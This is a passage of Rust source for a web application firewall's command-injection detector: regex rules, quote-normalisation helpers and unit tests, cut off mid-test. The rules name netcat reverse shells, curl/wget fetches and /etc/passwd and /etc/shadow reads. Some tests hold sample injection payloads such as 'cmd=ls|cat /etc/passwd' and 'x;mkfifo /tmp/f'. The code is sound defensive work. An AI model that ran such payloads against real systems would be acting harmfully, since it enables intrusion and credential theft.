use std::sync::LazyLock;

use regex::{Regex, RegexSet};
use waf_common::{DetectionResult, Phase, RequestCtx};

use super::{Check, Lane1BodyBudget, request_targets};

static RCE_DESCS: &[&str] = &[
    "shell command via pipe/semicolon (|; with command)",
    "$() command substitution",
    "backtick command substitution",
    "/etc/passwd path traversal",
    "/proc/self LFI",
    "/etc/shadow LFI",
    "&& chained command execution",
    "PHP code injection (<?php)",
    "cmd.exe execution",
    "PowerShell execution",
    "base64_decode() (common in webshells)",
    "system() call",
    "exec() call",
    "passthru() call",
    "shell_exec() call",
    "popen() call",
    "Windows %SYSTEMROOT%",
    "curl to external host (possible SSRF/C2)",
    "wget to external host",
    "nc/netcat reverse shell",
    "interpreter exec flag (sh -c / python -c / perl -e)",
];

// ── RCE-001 — separator followed by a shell command ──────────────────────────
//
// The original pattern was a bare `[|;`]\s*(cat|ls|…|id|…)` and blocked
// any text that merely *contained* a pipe next to a common word:
// `name | id | email` (an API field list), a markdown table row
// `| id | name | php |`, a cookie string `sid=abc; id=42`, or the
// inline code span `` `ls -la` `` in a doc. That is a 403 on ordinary
// business traffic, so the pattern now demands the *structure* of an
// injection instead of the presence of a word. Three discriminations,
// all of them things a regex can still see:
//
//  1. **Value-boundary prefix** — the separator must directly follow ONE
//     unbroken token that itself starts at a value boundary (start of
//     input, `=`, `"`, `:`, `,`, `[`, `{`, `(`, `?`, `'`). An injected
//     payload is appended to a parameter value (`?cmd=1;id`,
//     `{"cmd":"x|whoami"}`), so the data always sits directly in front
//     of the separator. Prose and tables put whitespace there
//     (`name | id`, `cd /tmp && rm -rf build`, `` Use `ls -la` ``) and
//     no longer match. This is the regex-level stand-in for the AST
//     rule's "leading stage must be a bare injected value"
//     (`rce_ast.cmd_chain_injection` in content_security/detectors.rs).
//  2. **Lower-case only** — only a lower-case name actually executes on
//     a POSIX backend, so dropping `(?i)` removes title-cased prose
//     (`Alexa | Echo Dot`, `Status | ID`) for free.
//  3. **Command class decides how much context is required**:
//       * unambiguous names (`whoami`, `mkfifo`, `wget`, …) are never
//         field names, so a bare occurrence is enough;
//       * ambiguous names (`id`, `cat`, `ls`, `php`, `base64`, `rm`,
//         `echo`, …) are ordinary words, so they need either a non-pipe
//         separator (`;`, `&&`, backtick, `||` — `x;id`) or an argument
//         (`x|base64 -d`, `1|echo pwned`). `?sort=name|id` and
//         `{"encoding":"hex|base64"}` stay clean;
//       * destructive/exfil names (`rm`, `chmod`, `dd`, `curl`, …) get
//         the one relaxation that lets blanks sit before the separator,
//         but only with a flag or path argument — this is what makes
//         `x && rm -rf /` visible to Lane1 while a pasted transcript
//         (`cd /tmp && rm -rf build`) still passes, because its separator
//         follows a *second* token, not the value head.
//
// A trailing `[^\w=.|-]`/end guard keeps `;id=42` (a cookie pair) and
// `|id|name|` (a field list) out while `;id` at the end of a value and
// `;id ` in front of an argument still fire.
//
// A shell skips any number of spaces and tabs after a separator and between a
// command and its argument, so those runs are unbounded here and in every
// shape below (`127.0.0.1;      id`). The space or tab between the value head
// and the separator stays refused in branches (a)-(c): that is what keeps
// `name | id` clean. A no-break space, vertical tab or other blank that is not
// a space, tab or line break is different: prose does not put one there,
// while the value-like head stops at it and a shell reads it as part of the
// word in front of the separator. Branch (e) takes it, for a non-pipe
// separator with the command directly behind it (`127.0.0.1\u{a0};id`), so
// French typography (`Bonjour\u{a0}; cat est un chat`) stays clean.
//
// Three further shapes are recognised, each scoped so the prose and field-list
// cases above stay clean. They are separate patterns ([`RCE_001_PIPE`],
// [`RCE_001_LINE`], [`RCE_001_QUOTED`]) reported as RCE-001, not alternatives
// of this one: added to [`RCE_SET`] they multiply the states its lazy DFA has
// to build, and on a 64 KiB body the set falls off the DFA and runs some 90
// times slower. On their own each costs about as much as one more pass of the
// set, and each runs only on a value that holds the characters it needs.
//
//  4. **A lone `|` in front of an ambiguous name** (`127.0.0.1|id`). Branch (b)
//     refuses a single pipe because `?sort=name|id` is a field list, and that
//     stays true: the token in front of the pipe has to look like the value an
//     injection is appended to (it ends in a digit, as an address, port or id
//     does, or carries an inner `.` or `/`, as a host name or a path does), or
//     the pipe has to open the value. A word such as `name` qualifies for
//     neither, and a markdown row `| id |` is excluded by allowing no space
//     between an opening pipe and the command.
//  5. **A newline (CR or LF) as the separator**, for every command class. A
//     shell reads a line break as `;`, but multi-line prose puts one after
//     every line, so this branch takes the value-like head of (4), or a value
//     that opens with the line break, and asks more of what follows: an
//     unambiguous name must end the line or be followed by whitespace or a
//     separator, and an ambiguous one must stand alone on its line or carry a
//     flag, path or numeric argument. `Skills:\npython`, `Hello\ncat food`,
//     a YAML `id: 5` line and a pretty-printed JSON `"id": 1` key all stay
//     clean. A shell skips blank lines and trailing blanks, so any number of
//     blanks may precede the break and any number of further breaks or blanks
//     may follow it (`127.0.0.1 \n\nid`). Any blank other than a line break
//     counts in front of the break, a no-break space included: the value-like
//     head stops at it, and a shell does not run it as part of the command
//     word. A separator may also end the line (`127.0.0.1;\nid`,
//     `127.0.0.1 &&\n  id`), since the shell then reads the command on the
//     next line; the head stays value-like, so a multi-line `;` list
//     (`pets=dog;\ncat;\nfish`) stays clean.
//  6. **A command word wrapped whole in quotes right behind a separator**
//     (`127.0.0.1;'curl' http://…`). The shell strips the quotes, but the
//     same text is a quoted CSV field (`"a";"id"`) or a JSON string, so this
//     shape takes RCE-001's value-boundary prefix and a separator, and then
//     asks for an argument that looks like one: a flag, or a token holding a
//     `/`, `.`, `:` or digit. `whoami` and `uname` need no argument, but then
//     must end the value (or the JSON string holding it) or be followed by
//     another separator, so `x;'whoami' is a command` stays clean.
//
// [`RceCheck::check`] also runs all four over a copy of each value with the
// shell's word-splitting quotes and empty expansions removed (see
// [`without_shell_quoting`]), so `w'h'oami`, `c"u"rl` and `who$()ami` read as
// the commands a shell would run.
const RCE_001: &str = concat!(
    // (1) value-boundary prefix
    r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`]{0,64})"#,
    r"(?:",
    // (a) any separator + unambiguous command, bare
    r"[|;&`]{1,2}[ \t]*",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (b) non-pipe separator + ambiguous command, bare
    r"(?:[;&`]{1,2}|\|\|)[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (c) any separator + ambiguous command carrying an argument
    r"[|;&`]{1,2}[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"[ \t]+[^\s;|&"'\]}]"#,
    r"|",
    // (d) blanks tolerated before the separator, but only for a
    //     destructive/exfil command with a flag or path argument
    r"[^\S\r\n]*[|;&`]{1,2}[ \t]*",
    r"(?:rm|chmod|chown|mkfifo|dd|shred|nc|ncat|netcat|wget|curl|base64|bash|sh|zsh|python[23]?|perl|ruby|php|cat)",
    r"[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,1}(?:[-+]{1,2}[a-z0-9]|[^\s;|&]{0,40}/)",
    r"|",
    // (e) a blank other than a space, tab or line break (a no-break space,
    //     vertical tab, form feed, ideographic space, …) between the value and
    //     a non-pipe separator, with the command directly behind it
    r"[^\S \t\r\n]+(?:[;&`]{1,2}|\|\|)",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
    r")",
);

/// RCE-001 shape 4: a lone `|` before an ambiguous command, behind a
/// value-like head or opening the value.
const RCE_001_PIPE: &str = concat!(
    r#"(?:^|[=?:,"'\[{(])"#,
    r"(?:(?:[^\s|;&`]{0,63}[0-9]|[^\s|;&`]{0,64}[./][A-Za-z0-9_-][^\s|;&`]{0,64})\|[ \t]*|\|)",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
);

/// RCE-001 shape 5: a line break as the separator, behind a value-like head or
/// opening the value, optionally with a separator and blanks in front of it.
const RCE_001_LINE: &str = concat!(
    r#"(?:(?:^|[=?:,"'\[{(])(?:[^\s|;&`]{0,63}[0-9]|[^\s|;&`]{0,64}[./][A-Za-z0-9_-][^\s|;&`]{0,64})|^|=)"#,
    r"[^\S\r\n]*(?:(?:[;&`]{1,2}|\|\|?)[^\S\r\n]*)?[\r\n][\r\n \t\x0b\x0c]*",
    r"(?:(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh)(?:$|[\s;|&`])",
    r"|(?:cat|ls|dir|sh|fish|nc|netcat|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64|chown|dd|shred)",
    r"(?:[ \t]*(?:$|[\r\n;|&`])|[ \t]+(?:[-+]{1,2}[A-Za-z0-9]|[^\s;|&`]{0,40}/|[0-9])))",
);

/// RCE-001 shape 6: a command word wrapped whole in quotes right behind a
/// separator, followed by an argument, or (`whoami`, `uname`) by the end of the
/// value or another separator. A `"` counts as the end of the value: it closes
/// the JSON string the value sits in (`{"host":"1;'whoami'"}`).
///
/// Any run of blanks other than a line break may sit in front of the separator
/// (`127.0.0.1    ;'curl' …`), as RCE-018/019 allow for the unquoted twin; a
/// vertical tab, form feed or no-break space counts as a blank there, because
/// the value-like head stops at it while a shell reads it as part of the word
/// in front of the separator. A double quote may carry the backslash JSON
/// escapes it with (`{"host":"1;\"curl\" …"}`), because Lane 1 reads a JSON
/// body undecoded; the `\` of a closing `\"` also ends an argument-less
/// `whoami` or `uname`.
const RCE_001_QUOTED: &str = concat!(
    r#"(?:^[^\s|;&`]{0,64}|[=?:,"'\[{(][^\s|;&`]{0,64})[^\S\r\n]*"#,
    r"(?:[;&`\r\n]{1,2}|\|\|?)[ \t]*",
    r#"(?:(?:'(?:whoami|uname)'|\\?"(?:whoami|uname)\\?")[ \t]*(?:$|[;|&`\r\n"\\])"#,
    r"|(?:'(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)'",
    r#"|\\?"(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)\\?")"#,
    r#"[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9]))"#,
);

/// Fail-closed compile result (Low-1): see the equivalent comment in
/// `sql_injection.rs` for the full rationale. `None` means the pattern set
/// failed to compile; `check()` then treats every request as a match
/// (fail-closed) instead of falling back to `RegexSet::empty()`, which would
/// match nothing and fail open.
static RCE_SET: LazyLock<Option<RegexSet>> = LazyLock::new(|| {
    match RegexSet::new([
        RCE_001,
        // ── RCE-002 — $() command substitution ───────────────────────────────
        // `$ (…)` with a space is NOT command substitution in any shell, so the
        // original `\$\s*\(` only added false positives on prose
        // (`total is $ (USD) 42`). Requiring the tight `$(` and rejecting a
        // following `.`/`(` also clears the single most common benign hit:
        // jQuery (`$(document).ready(…)`, `$('#a').val(1)`).
        r"\$\([^)]{1,200}\)(?:$|[^.(])",
        // ── RCE-003 — backtick command substitution ──────────────────────────
        // `` `[^`]{1,200}` `` matched every markdown inline code span, i.e. a
        // 403 on any doc/comment/issue body. Same value-boundary prefix as
        // RCE-001 (an injected `` `id` `` sits directly behind the value head,
        // a code span in prose does not) plus the requirement that the span
        // actually starts with a command word.
        concat!(
            r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`]{0,64})"#,
            r"`[ \t]*(?:/[a-z][a-z0-9/_.-]{0,24}/)?",
            r"(?:cat|ls|dir|id|whoami|uname|wget|curl|nc|ncat|nmap|bash|sh|zsh|python[23]?|perl|ruby|php",
            r"|rm|chmod|mkfifo|echo|base64|touch|mv|cp|dd|env|printenv|hostname|ifconfig|netstat|ps|which",
            r"|system|exec|powershell|cmd)",
            r"\b[^`]{0,200}`",
        ),
        // Sensitive file paths
        r"(?i)/etc/passwd",
        r"(?i)/proc/self",
        r"(?i)/etc/shadow",
        // ── RCE-007 — `&&` chained command ───────────────────────────────────
        // Same value-boundary prefix as RCE-001 (see there), which is what
        // separates an injected `?x=1 && ls` from a pasted transcript
        // (`cd /tmp && ls`) or prose. Because the prefix already does the
        // filtering, a *bare* command with blanks around `&&` is safe to keep
        // here — that is the one shape RCE-001 branch (a)/(b) cannot see.
        concat!(
            r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`]{0,64})[^\S\r\n]*"#,
            r"&&[ \t]*(?:cat|ls|wget|curl|bash|sh|nc|nmap|python|perl|ruby|rm|chmod|echo|base64|mkfifo)\b",
        ),
        // PHP opening tag
        r"<\?php",
        // ── RCE-009 — cmd.exe ────────────────────────────────────────────────
        // The bare word blocked every Windows incident ticket that names the
        // binary ("cmd.exe crashed on the CI runner"). An execution attempt is
        // either a full path to the binary or an invocation with a switch.
        r"(?i)(?:[\\/]cmd\.exe\b|cmd\.exe\b[\s\x22']{0,4}[/-][a-z])",
        // ── RCE-010 — PowerShell ─────────────────────────────────────────────
        // Same reasoning: `\bpowershell\b` blocked "run the powershell script".
        // Require the invocation shape (a path, or a switch such as `-nop`,
        // `-enc`, `-w hidden`).
        r"(?i)(?:[\\/]powershell(?:\.exe)?\b|\bpowershell(?:\.exe)?\b[\s\x22']{0,4}[-/][a-z])",
        // PHP functions commonly used in webshells
        r"(?i)\bbase64_decode\s*\(",
        r"(?i)\bsystem\s*\(",
        // `exec(` — but not the JavaScript method call `re.exec(s)` /
        // `$exec(`, which is ordinary code in a snippet-sharing or code-review
        // payload. A PHP webshell `exec($_GET['c'])` still fires.
        r"(?i)(?:^|[^\w.$])exec\s*\(",
        r"(?i)\bpassthru\s*\(",
        r"(?i)\bshell_exec\s*\(",
        r"(?i)\bpopen\s*\(",
        // Windows %SYSTEMROOT%
        r"(?i)%SystemRoot%",
        // ── RCE-018/019 — curl / wget fetching an external URL ───────────────
        // `\bcurl\s+https?://` blocked every API-documentation payload that
        // shows a copy-paste example, which is the single most common body an
        // API/dev-tools product receives. What makes a fetch an attack is that
        // it is *chained onto something else* — a separator in front of it —
        // not that a URL follows the word. The chained form is what RCE-001
        // branch (d) sees too; these keep their own rule id for the flagged
        // variants (`;curl -sk -o /tmp/p https://…`).
        r"(?i)[|;&`][ \t]*curl[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
        r"(?i)[|;&`][ \t]*wget[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
        // ── RCE-020 — netcat reverse / bind shell ────────────────────────────
        // The original `\bnc\b.*-[el]` had an unbounded `.*`: any text
        // containing the token `nc` and, anywhere later in the same value, a
        // `-e`/`-l` matched (`{"state":"nc","tag":"e-learning"}`). The flag has
        // to belong to the same invocation, so it must arrive within a few
        // argument tokens.
        r"(?i)\bnc(?:at)?[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,4}-[el]\b",
        // Interpreter exec flag: `sh -c id`, `bash -c "..."`, `python -c "..."`,
        // `perl -e`, `ruby -e`, `node -e`, `--command`/`-eval` variants. Plain
        // command injection through an interpreter that carries no shell
        // metacharacter otherwise slips past every pattern above.
        r"(?i)\b(?:sh|bash|zsh|ksh|dash|ash|busybox|python[0-9.]*|perl|ruby|node|nodejs|php|pwsh|powershell)\s+-{1,2}(?:c|e|eval|command)\b",
    ]) {
        Ok(set) => Some(set),
        Err(e) => {
            tracing::error!(
                "BUG: RCE regex set failed to compile: {e} — failing closed \
                 (this checker will now flag every request until the code is fixed)"
            );
            None
        }
    }
});

/// RCE-001's four patterns as standalone matchers: the three scoped shapes for
/// every value, and all four for the copy of a value with its word-splitting
/// quotes and empty expansions removed.
struct Rce001 {
    base: Regex,
    pipe: Regex,
    line: Regex,
    quoted: Regex,
}

impl Rce001 {
    /// Shapes 4, 5 and 6, each only on a value that holds its separator (and,
    /// for shape 6, a quote).
    fn scoped_shapes_match(&self, value: &str) -> bool {
        (value.contains('|') && self.pipe.is_match(value))
            || (value.contains(['\r', '\n']) && self.line.is_match(value))
            || (value.contains(['\'', '"'])
                && value.contains([';', '&', '|', '`', '\r', '\n'])
                && self.quoted.is_match(value))
    }

    /// Every RCE-001 shape.
    fn any_shape_matches(&self, value: &str) -> bool {
        self.base.is_match(value) || self.scoped_shapes_match(value)
    }
}

/// Compiled from the same constants as the set entry, so the two cannot drift;
/// `None` fails closed exactly as a failed set does.
static RCE_001_MATCHERS: LazyLock<Option<Rce001>> = LazyLock::new(|| {
    let compiled = Regex::new(RCE_001).and_then(|base| {
        Ok(Rce001 {
            base,
            pipe: Regex::new(RCE_001_PIPE)?,
            line: Regex::new(RCE_001_LINE)?,
            quoted: Regex::new(RCE_001_QUOTED)?,
        })
    });
    match compiled {
        Ok(matchers) => Some(matchers),
        Err(e) => {
            tracing::error!(
                "BUG: RCE-001 failed to compile: {e} — failing closed \
                 (this checker will now flag every request until the code is fixed)"
            );
            None
        }
    }
});

/// `value` with the empty shell expansions and the shell quoting that splits a
/// word removed, or `None` when nothing was removed, so the common case
/// allocates nothing.
///
/// Empty expansions go first (see [`without_empty_expansions`]), so the
/// quoting they leave behind (`wh$'o'ami` becomes `wh'o'ami`) is removed as
/// below.
fn without_shell_quoting(value: &str) -> Option<String> {
    let expanded = without_empty_expansions(value);
    let text = expanded.as_deref().unwrap_or(value);
    without_split_quotes(text).or(expanded)
}

/// `value` with the shell expansions that expand to nothing removed, and with
/// the `$` of an ANSI-C quote dropped so `$'…'` reads as a plain `'…'`; `None`
/// when there is neither.
///
/// Outside a function `$@` and `$*` are empty, and so are `$()` and `${}`, so a
/// shell joins `w$@hoami` and `who$()ami` back into `whoami`. An empty pair of
/// backticks expands to nothing as well, but a backtick is also RCE-001's
/// separator and a run of three opens a Markdown code fence, so a pair is
/// dropped only between two word characters (`w``hoami`). The positional
/// parameters `$1` to `$9` are empty in `sh -c '…'` run with no arguments, so
/// they are dropped wherever a word character or another `$` follows them,
/// whatever precedes: inside a word (`w$1hoami`), at its start (`;$1whoami`)
/// and in a run (`w$1$2hoami`, `w$@$1hoami`). A `$1` followed by anything
/// else is a price or a placeholder (`cost=$1;id=7`) and stays. `$0` is never
/// dropped: it expands to the shell's name.
fn without_empty_expansions(value: &str) -> Option<String> {
    if !value.contains(['$', '`']) {
        return None;
    }
    let bytes = value.as_bytes();
    let word_at = |k: Option<usize>| k.and_then(|k| bytes.get(k)).copied().is_some_and(is_shell_word);

    // Byte offsets to drop, ascending; every one is an ASCII byte.
    let mut drop = Vec::new();
    let mut at = 0;
    while let Some(&b) = bytes.get(at) {
        let len = match (b, bytes.get(at + 1), bytes.get(at + 2)) {
            (b'$', Some(b'@' | b'*'), _) => 2,
            (b'$', Some(b'('), Some(b')')) | (b'$', Some(b'{'), Some(b'}')) => 3,
            (b'$', Some(b'\''), _) => 1,
            // `$1`-`$9` in front of a word character or another `$`.
            (b'$', Some(b'1'..=b'9'), next) if next.copied().is_some_and(|n| is_shell_word(n) || n == b'$') => 2,
            // An empty backtick pair, only between word characters.
            (b'`', Some(b'`'), _) if word_at(at.checked_sub(1)) && word_at(Some(at + 2)) => 2,
            _ => 0,
        };
        drop.extend(at..at + len);
        at += len.max(1);
    }
    (!drop.is_empty()).then(|| without_offsets(value, &drop))
}

/// `value` without the bytes at `drop` (ascending offsets of ASCII bytes, so
/// each is also the offset of a whole `char`).
fn without_offsets(value: &str, drop: &[usize]) -> String {
    value
        .char_indices()
        .filter(|(at, _)| drop.binary_search(at).is_err())
        .map(|(_, c)| c)
        .collect()
}

/// `value` with the shell quoting that splits a word removed, or `None` when
/// nothing was removed.
///
/// A shell joins `w'h'oami`, `c"u"rl`, `n\c` and `who^ami` (the last under
/// `cmd.exe`) back into `whoami`, `curl`, `nc` and `whoami`; this is the
/// quote-removal half of the `ModSecurity` `t:cmdLine` transformation. It is
/// applied the way a shell applies it, one word at a time (a run of letters,
/// digits, `_` and quoting characters), and only where it changes a word:
///
/// * a `'` or `"` is removed only when the word holds an even number of that
///   quote and at least one of them sits between two word characters. That is
///   quote splitting. A quote that only wraps a whole word (`"id"`, a CSV field
///   or a JSON string) and a lone apostrophe (`i'd`, `user's`) are left alone,
///   so `"name";"id"` does not turn into `name;id`;
/// * a `\` or `^` is removed only between two word characters.
///
/// The other half of `t:cmdLine`, mapping `;` and `,` to a space, is
/// deliberately not applied: RCE-001 anchors on `;` as a command separator, so
/// mapping it away would hide `;w'h'oami` from the very pattern this copy
/// exists for.
fn without_split_quotes(value: &str) -> Option<String> {
    let bytes = value.as_bytes();
    if !bytes.iter().copied().any(is_shell_quoting) {
        return None;
    }

    // Byte offsets to drop, ascending. Every one is an ASCII byte, so it is
    // also the offset of a whole `char`.
    let mut drop = Vec::new();
    let mut offset = 0;
    for word in bytes.split(|&b| !(is_shell_word(b) || is_shell_quoting(b))) {
        if word.iter().copied().any(is_shell_quoting) {
            split_quoting(word, offset, &mut drop);
        }
        // `split` consumes exactly one separator byte after each word.
        offset += word.len() + 1;
    }
    (!drop.is_empty()).then(|| without_offsets(value, &drop))
}

const fn is_shell_quoting(b: u8) -> bool {
    matches!(b, b'\\' | b'"' | b'\'' | b'^')
}

const fn is_shell_word(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

/// Push the offsets (relative to `base`) of the quoting bytes in one shell
/// `word` that split it; see [`without_shell_quoting`].
fn split_quoting(word: &[u8], base: usize, drop: &mut Vec<usize>) {
    // A quoting byte is enclosed when its run of quoting bytes has a word
    // byte on both sides. `word` holds only word and quoting bytes, so a run
    // that neither starts the word nor reaches its end is enclosed.
    let mut enclosed = vec![false; word.len()];
    let mut run_start = None;
    for (k, &b) in word.iter().enumerate() {
        if is_shell_quoting(b) {
            run_start.get_or_insert(k);
        } else if let Some(start) = run_start.take()
            && start > 0
            && let Some(run) = enclosed.get_mut(start..k)
        {
            run.fill(true);
        }
    }

    // A quote character splits the word when one of them is enclosed and
    // they pair up, as the shell requires of a quote.
    let splits = |quote: u8| {
        let mut quotes = word.iter().zip(&enclosed).filter(|(b, _)| **b == quote);
        let count = quotes.clone().count();
        count % 2 == 0 && quotes.any(|(_, inside)| *inside)
    };
    let (single, double) = (splits(b'\''), splits(b'"'));

    for (k, (&b, &inside)) in word.iter().zip(&enclosed).enumerate() {
        let removable = match b {
            b'\'' => single,
            b'"' => double,
            b'\\' | b'^' => inside,
            _ => false,
        };
        if removable {
            drop.push(base + k);
        }
    }
}

/// Remote Code Execution / Command Injection detection checker.
pub struct RceCheck {
    /// How much request body this detector will read. See [`Lane1BodyBudget`].
    body_budget: Lane1BodyBudget,
}

impl RceCheck {
    /// The detector with **no** body budget — the pre-budget behaviour.
    ///
    /// Not the shipping construction: the engine builds all four detectors
    /// through [`Self::with_body_budget`] with the compiled
    /// `[content_security.lane1]` budget, which defaults to 64 KiB. This
    /// constructor exists for callers that thread no operator config at all —
    /// the G1 parity suite and unit tests — where an unbounded body is what the
    /// frozen comparison needs.
    pub const fn new() -> Self {
        Self {
            body_budget: Lane1BodyBudget::UNLIMITED,
        }
    }

    /// The same detector under an operator-configured Lane 1 body budget.
    #[must_use]
    pub const fn with_body_budget(body_budget: Lane1BodyBudget) -> Self {
        Self { body_budget }
    }
}

impl Default for RceCheck {
    fn default() -> Self {
        Self::new()
    }
}

impl Check for RceCheck {
    fn check(&self, ctx: &RequestCtx) -> Option<DetectionResult> {
        if !ctx.host_config.defense_config.rce {
            return None;
        }

        let (Some(set), Some(rce_001)) = (RCE_SET.as_ref(), RCE_001_MATCHERS.as_ref()) else {
            // Fail-closed: the pattern set failed to compile at startup.
            return Some(DetectionResult {
                rule_id: Some("RCE-000".to_string()),
                rule_name: "RCE".to_string(),
                phase: Phase::Rce,
                detail: "fail-closed: RCE pattern set failed to compile at startup".to_string(),
            });
        };

        for (location, value) in request_targets(ctx, self.body_budget) {
            let matches = set.matches(&value);
            if matches.matched_any() {
                let idx = matches.iter().next().unwrap_or(0);
                let desc = RCE_DESCS.get(idx).copied().unwrap_or("RCE pattern");
                return Some(DetectionResult {
                    rule_id: Some(format!("RCE-{:03}", idx + 1)),
                    rule_name: "RCE".to_string(),
                    phase: Phase::Rce,
                    detail: format!("{desc} detected in {location}"),
                });
            }
            let desc = RCE_DESCS.first().copied().unwrap_or("RCE pattern");
            if rce_001.scoped_shapes_match(&value) {
                return Some(DetectionResult {
                    rule_id: Some("RCE-001".to_string()),
                    rule_name: "RCE".to_string(),
                    phase: Phase::Rce,
                    detail: format!("{desc} detected in {location}"),
                });
            }
            // Quote splitting (`;w'h'oami`): the shell joins the pieces back
            // into one word, so RCE-001 looks at the value the way it will.
            if let Some(unquoted) = without_shell_quoting(&value)
                && rce_001.any_shape_matches(&unquoted)
            {
                return Some(DetectionResult {
                    rule_id: Some("RCE-001".to_string()),
                    rule_name: "RCE".to_string(),
                    phase: Phase::Rce,
                    detail: format!("{desc} detected in {location} after shell quote removal"),
                });
            }
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bytes::Bytes;
    use std::collections::HashMap;
    use std::net::IpAddr;
    use std::sync::Arc;
    use waf_common::{DefenseConfig, HostConfig};

    fn make_ctx(query: &str, body: &str) -> RequestCtx {
        RequestCtx {
            req_id: "test".to_string(),
            client_ip: "127.0.0.1".parse::<IpAddr>().unwrap(),
            client_port: 0,
            method: "POST".to_string(),
            host: "example.com".to_string(),
            port: 80,
            path: "/".to_string(),
            query: query.to_string(),
            headers: HashMap::new(),
            body_preview: Bytes::from(body.to_string()),
            content_length: body.len() as u64,
            is_tls: false,
            host_config: Arc::new(HostConfig {
                defense_config: DefenseConfig {
                    rce: true,
                    ..DefenseConfig::default()
                },
                ..HostConfig::default()
            }),
            geo: None,
        }
    }

    #[test]
    fn detects_pipe_command() {
        let checker = RceCheck::new();
        let ctx = make_ctx("cmd=ls|cat /etc/passwd", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_etc_passwd() {
        let checker = RceCheck::new();
        let ctx = make_ctx("file=../../etc/passwd", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_subshell() {
        let checker = RceCheck::new();
        let ctx = make_ctx("", "cmd=$(id)");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn allows_clean_request() {
        let checker = RceCheck::new();
        let ctx = make_ctx("action=save&name=hello", "");
        assert!(checker.check(&ctx).is_none());
    }

    #[test]
    fn detects_interpreter_exec_flag() {
        let checker = RceCheck::new();
        for payload in [
            "cmd=sh -c id",
            "cmd=bash -c \"whoami\"",
            "cmd=python -c print(1)",
            "x=perl -e system",
        ] {
            let ctx = make_ctx(payload, "");
            let hit = checker.check(&ctx);
            assert!(hit.is_some(), "interpreter exec flag must be detected: {payload}");
            assert_eq!(
                hit.and_then(|r| r.rule_id).as_deref(),
                Some("RCE-021"),
                "new pattern must be the last rule id (indices below it unchanged): {payload}"
            );
        }
    }

    /// The reported production false positive: an API field list. A pipe next
    /// to the word `id` is a column enumeration, not command injection.
    #[test]
    fn field_list_with_pipes_is_allowed() {
        let checker = RceCheck::new();
        for (query, body) in [
            ("fields=name | id | email", ""),
            ("", r#"{"fields":"name | id | email"}"#),
            ("", "| id | name | php | ruby |\n|----|----|----|----|"),
            ("", r#"{"title":"Home | About | Contact"}"#),
            ("sort=name|id", ""),
            ("", r#"{"filter":"type|id|name"}"#),
            ("", r#"{"encoding":"hex|base64","charset":"utf-8"}"#),
            ("", r#"{"shells":"sh|bash|zsh"}"#),
            ("", r#"{"pets":"cat|fish|dog"}"#),
            ("", r#"{"states":"ab|nc|ny"}"#),
        ] {
            let ctx = make_ctx(query, body);
            assert!(
                checker.check(&ctx).is_none(),
                "field/enumeration list must not fire: {query:?} {body:?}"
            );
        }
    }

    /// Ops / documentation payloads that merely *mention* shell syntax.
    #[test]
    fn documentation_and_ops_text_is_allowed() {
        let checker = RceCheck::new();
        for body in [
            "Use `ls -la` and `git status` to inspect the tree",
            r#"{"tpl":"`code` and `git diff` are inline"}"#,
            r#"{"note":"rm is a Unix command; echo prints text"}"#,
            r#"{"cmd_doc":"cd /tmp && rm -rf build   # pasted shell transcript"}"#,
            r#"{"ticket":"chmod on /srv/app was wrong; please review"}"#,
            r#"{"cookie_like":"sid=abc123; id=42; path=/"}"#,
            r#"{"style":"color:red; background:blue; display:none"}"#,
            r#"{"body":"Please run the migration; then verify the report"}"#,
            r#"{"price":"total is $ (USD) 42 (approx)"}"#,
            r#"{"jq":"$(document).ready(function(){ $('#a').val(1); });"}"#,
            r#"{"snippet":"const m = re.exec(s); el.textContent = m[0];"}"#,
            r#"{"build":"npm run build","start":"node server.js"}"#,
            r#"{"device":"Alexa | Echo Dot","status":"Online | Ready"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_none(), "benign document must not fire: {body}");
        }
    }

    /// The tight injection shapes the narrowing must keep: a payload appended
    /// directly to a parameter value.
    #[test]
    fn tight_injection_shapes_still_detected() {
        let checker = RceCheck::new();
        for (query, body) in [
            ("id=1;id", ""),
            ("x=1|whoami", ""),
            ("x=1||id", ""),
            ("x=1&&whoami", ""),
            ("cmd=ls|cat /etc/passwd", ""),
            ("", r#"{"cmd":"1|echo pwned"}"#),
            ("", r#"{"cmd":"x|base64 -d"}"#),
            ("", r#"{"cmd":"x;chmod 777 /tmp/s"}"#),
            ("", r#"{"cmd":"x;mkfifo /tmp/f"}"#),
